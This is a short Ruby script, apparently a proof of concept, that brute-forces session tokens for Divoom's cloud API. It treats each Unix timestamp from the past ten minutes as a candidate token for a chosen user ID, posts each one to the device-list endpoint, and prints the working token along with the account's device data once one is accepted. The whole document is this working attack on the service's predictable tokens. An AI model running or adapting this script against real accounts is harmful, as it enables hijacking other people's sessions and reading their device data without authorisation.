require "net/http"
require "json"

USER_ID = Integer(ENV.fetch("DIVOOM_USER_ID"))

http = Net::HTTP.new("appin.divoom-gz.com", 443)
http.use_ssl = true

now = Time.now.to_i
end_time = now - (10 * 60)  # 10 minutes ago

puts "Brute forcing tokens for UserId #{USER_ID}"
puts "Range: #{now} down to #{end_time} (#{now - end_time} attempts)"
puts

now.downto(end_time) do |token|
  req = Net::HTTP::Post.new("/Device/GetListV2")
  req.body = JSON.dump({
    "UserId" => USER_ID,
    "Token" => token
  })
  
  response = JSON.parse(http.request(req).body)
  
  if response["ReturnCode"] == 0
    puts "\nSUCCESS! Token: #{token}"
    puts "Found after #{now - token} attempts (#{now - token} seconds ago)"
    puts JSON.pretty_generate(response)
    exit
  end
  
  # Progress every 60 seconds worth
  elapsed = now - token
  if elapsed % 60 == 0
    print "\r#{elapsed}/#{now - end_time} checked..."
    $stdout.flush
  end
end

puts "\nNo valid token found in the last 10 minutes"
